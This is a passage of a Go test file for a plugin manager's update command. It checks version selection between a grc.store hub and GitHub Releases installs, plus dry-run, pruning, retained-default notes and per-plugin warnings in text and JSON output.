			if _, err := runUpdate(t, hub, inst, tc.opts); err != nil {
				t.Errorf("update (%s) without a config: %v", tc.name, err)
			}
		})
	}
}

// With --json, install's progress is not printed, but its security warnings
// are kept on each result, and only on the plugin that raised them.
func TestUpdate_JSONKeepsInstallWarnings(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/quiet", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	hub.details["acme/quiet"] = hubRecord("acme/quiet", testPin, "1.1.0", "1.0.0")
	noDigest := "hub recorded no index digest for acme/scanner:1.2.0; skipping registry-divergence cross-check"
	inst.warn = map[string][]string{"acme/scanner@1.2.0": {noDigest}}

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	got := resultsByName(results)
	if w := got["acme/scanner"].Warnings; !reflect.DeepEqual(w, []string{noDigest}) {
		t.Errorf("acme/scanner warnings = %q", w)
	}
	if w := got["acme/quiet"].Warnings; len(w) != 0 {
		t.Errorf("acme/quiet carries another plugin's warnings: %q", w)
	}

	// The text report prints the warning as install does.
	_, hub, inst = updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	inst.warn = map[string][]string{"acme/scanner@1.2.0": {noDigest}}
	out, _ := runUpdate(t, hub, inst, UpdateOptions{})
	if strings.Count(out, "Warning: "+noDigest) != 1 {
		t.Errorf("expected install's warning once in the text report:\n%s", out)
	}
}

func TestUpdate_PrefersGRCStoreOverGitHubReleases(t *testing.T) {
	t.Run("mixed grc.store 1.0.0 and GitHub Releases 1.1.0 updates to hub 1.2.0", func(t *testing.T) {
		github := manifest.Plugin{Name: "acme/scanner", Version: "1.1.0", BinaryPath: filepath.Join("released", "scanner")}
		ghOnly := manifest.Plugin{Name: "acme/released", Version: "1.0.0", BinaryPath: filepath.Join("released", "other")}
		localOnly := manifest.Plugin{Name: "local/mine", Version: "local", BinaryPath: filepath.Join("local", "mine")}
		_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), github, ghOnly, localOnly)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")

		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update JSON: %v", err)
		}
		if got := strings.Join(inst.calls, ","); got != "acme/scanner@1.2.0" {
			t.Errorf("inst.calls = %q, want acme/scanner@1.2.0", got)
		}
		got := resultsByName(results)
		if r := got["acme/scanner"]; r.Status != UpdateStatusUpdated || r.From != "1.0.0" || r.To != "1.2.0" {
			t.Errorf("acme/scanner JSON = %+v, want status=%q from=1.0.0 to=1.2.0", r, UpdateStatusUpdated)
		}
		if r := got["acme/released"]; r.Status != UpdateStatusSkipped || r.From != "1.0.0" {
			t.Errorf("acme/released = %+v, want skipped at 1.0.0", r)
		}
		if r := got["local/mine"]; r.Status != UpdateStatusSkipped || r.From != "local" {
			t.Errorf("local/mine = %+v, want skipped at local", r)
		}

		// Also verify text output on a fresh fixture.
		_, hub, inst = updateFixture(t, grcEntry("acme/scanner", "1.0.0"), github)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
		out, err := runUpdate(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update text: %v", err)
		}
		if !strings.Contains(out, "Updated acme/scanner 1.0.0 -> 1.2.0") {
			t.Errorf("expected text update line in:\n%s", out)
		}
	})

	t.Run("mixed grc.store 1.0.0 and GitHub Releases 1.1.0 is up to date when hub latest is 1.0.0", func(t *testing.T) {
		github := manifest.Plugin{Name: "acme/scanner", Version: "1.1.0", BinaryPath: filepath.Join("released", "scanner")}
		_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), github)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.0.0")

		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update: %v", err)
		}
		if len(inst.calls) != 0 {
			t.Errorf("expected no installs, got %v", inst.calls)
		}
		if len(results) != 1 || results[0].Status != UpdateStatusUpToDate || results[0].From != "1.0.0" {
			t.Errorf("got %+v, want status=%q from=1.0.0", results, UpdateStatusUpToDate)
		}
	})

	t.Run("dry-run on multiple grc.store and newer GitHub Releases reports grc.store version without modifying manifest", func(t *testing.T) {
		github := manifest.Plugin{Name: "acme/scanner", Version: "1.5.0", BinaryPath: filepath.Join("released", "scanner")}
		binDir, hub, inst := updateFixture(t,
			grcEntry("acme/scanner", "1.0.0"),
			grcEntry("acme/scanner", "1.1.0"),
			github,
		)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")
		before, err := os.ReadFile(filepath.Join(binDir, "plugins.json"))
		if err != nil {
			t.Fatal(err)
		}

		out, err := runUpdate(t, hub, inst, UpdateOptions{DryRun: true, Prune: true})
		if err != nil {
			t.Fatalf("Update --dry-run: %v\n%s", err, out)
		}
		if len(inst.calls) != 0 {
			t.Errorf("dry run installed %v", inst.calls)
		}
		after, _ := os.ReadFile(filepath.Join(binDir, "plugins.json"))
		if !bytes.Equal(before, after) {
			t.Error("dry run changed plugins.json")
		}
		for _, want := range []string{
			"Would update acme/scanner 1.1.0 -> 1.2.0",
			"  Would prune acme/scanner 1.0.0",
			"  Would prune acme/scanner 1.1.0",
			"  Note: version 1.5.0 from another installation source (not from grc.store) would remain installed and continue to be selected by unversioned pvtr run",
		} {
			if !strings.Contains(out, want) {
				t.Errorf("expected %q in:\n%s", want, out)
			}
		}
		if strings.Contains(out, "Would prune acme/scanner 1.5.0") {
			t.Errorf("dry run offered to prune GitHub Releases version 1.5.0:\n%s", out)
		}

		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{DryRun: true, Prune: true})
		if err != nil {
			t.Fatalf("Update --dry-run --json: %v", err)
		}
		if len(results) != 1 || results[0].RetainedDefault == nil || results[0].RetainedDefault.Version != "1.5.0" || results[0].RetainedDefault.Source != "other" {
			t.Errorf("unexpected JSON retainedDefault: %+v", results)
		}
	})

	t.Run("prune removes old grc.store versions and keeps newer GitHub Releases entry and binary", func(t *testing.T) {
		github := manifest.Plugin{Name: "acme/scanner", Version: "1.5.0", BinaryPath: filepath.Join("released", "scanner")}
		binDir, hub, inst := updateFixture(t,
			grcEntry("acme/scanner", "1.0.0"),
			grcEntry("acme/scanner", "1.1.0"),
			github,
		)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")

		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{Prune: true})
		if err != nil {
			t.Fatalf("Update --prune: %v", err)
		}
		if len(results) != 1 || results[0].From != "1.1.0" || results[0].To != "1.2.0" || results[0].Status != UpdateStatusUpdated {
			t.Fatalf("unexpected result: %+v", results)
		}
		if results[0].RetainedDefault == nil || results[0].RetainedDefault.Version != "1.5.0" || !strings.Contains(results[0].RetainedDefault.Note, "unversioned pvtr run") {
			t.Errorf("expected retainedDefault note for 1.5.0, got %+v", results[0].RetainedDefault)
		}
		if len(results[0].Warnings) != 0 {
			t.Errorf("runtime-default note should not overload Warnings: %+v", results[0].Warnings)
		}
		if got := strings.Join(results[0].Pruned, ","); got != "1.0.0,1.1.0" {
			t.Errorf("pruned = %q, want 1.0.0,1.1.0", got)
		}
		if got := strings.Join(installedKeys(t, binDir), ","); got != "acme/scanner@1.2.0,acme/scanner@1.5.0" {
			t.Errorf("installed = %s, want acme/scanner@1.2.0,acme/scanner@1.5.0", got)
		}
		if !exists(filepath.Join(binDir, github.BinaryPath)) {
			t.Error("prune deleted GitHub Releases binary")
		}
		for _, v := range []string{"1.0.0", "1.1.0"} {
			if exists(filepath.Join(binDir, "acme", "scanner", v, "scanner")) {
				t.Errorf("old grc.store binary %s was not removed", v)
			}
		}
	})

	t.Run("notes newer GitHub Releases default in text and JSON when retained above updated version", func(t *testing.T) {
		github := manifest.Plugin{Name: "acme/scanner", Version: "1.5.0", BinaryPath: filepath.Join("released", "scanner")}
		_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.1.0"), github)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0")

		out, err := runUpdate(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update text: %v", err)
		}
		for _, want := range []string{
			"Updated acme/scanner 1.1.0 -> 1.2.0",
			"  Note: version 1.5.0 from another installation source (not from grc.store) remains installed and is still selected by unversioned pvtr run (targets that pin a version keep using their pinned version).",
		} {
			if !strings.Contains(out, want) {
				t.Errorf("expected %q in:\n%s", want, out)
			}
		}

		_, hub, inst = updateFixture(t, grcEntry("acme/scanner", "1.1.0"), github)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0")
		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update JSON: %v", err)
		}
		if len(results) != 1 || results[0].RetainedDefault == nil || results[0].RetainedDefault.Version != "1.5.0" || results[0].RetainedDefault.Source != "other" {
			t.Errorf("unexpected JSON retainedDefault: %+v", results)
		}
		if len(results[0].Warnings) != 0 {
			t.Errorf("runtime-default note should not populate Warnings: %+v", results[0].Warnings)
		}
	})

	t.Run("notes semver-equal v-prefixed other-source entry that wins Manifest.Latest tie-break", func(t *testing.T) {
		other := manifest.Plugin{Name: "acme/scanner", Version: "v1.2.0", BinaryPath: filepath.Join("released", "scanner")}
		binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.1.0"), other)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0")

		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update JSON: %v", err)
		}
		m, err := manifest.Load(binDir)
		if err != nil {
			t.Fatalf("load manifest: %v", err)
		}
		latest := m.Latest("acme/scanner")
		if latest == nil || latest.Version != "v1.2.0" || latest.Coordinate != "" {
			t.Fatalf("expected Manifest.Latest to pick v1.2.0, got %+v", latest)
		}
		if len(results) != 1 || results[0].RetainedDefault == nil || results[0].RetainedDefault.Version != "v1.2.0" {
			t.Errorf("expected RetainedDefault to match Manifest.Latest (v1.2.0), got %+v", results)
		}
	})

	t.Run("omits retained default note when updated grc.store version becomes newest installed", func(t *testing.T) {
		github := manifest.Plugin{Name: "acme/scanner", Version: "1.2.0", BinaryPath: filepath.Join("released", "scanner")}
		_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.1.0"), github)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.5.0", "1.1.0")

		out, err := runUpdate(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update text: %v", err)
		}
		if strings.Contains(out, "Note:") {
			t.Errorf("unexpected retained-default note when updated version 1.5.0 is newest:\n%s", out)
		}

		_, hub, inst = updateFixture(t, grcEntry("acme/scanner", "1.1.0"), github)
		hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.5.0", "1.1.0")
		results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
		if err != nil {
			t.Fatalf("Update JSON: %v", err)
		}
		if len(results) != 1 || results[0].RetainedDefault != nil {
			t.Errorf("expected nil RetainedDefault, got %+v", results[0].RetainedDefault)
		}
	})
}
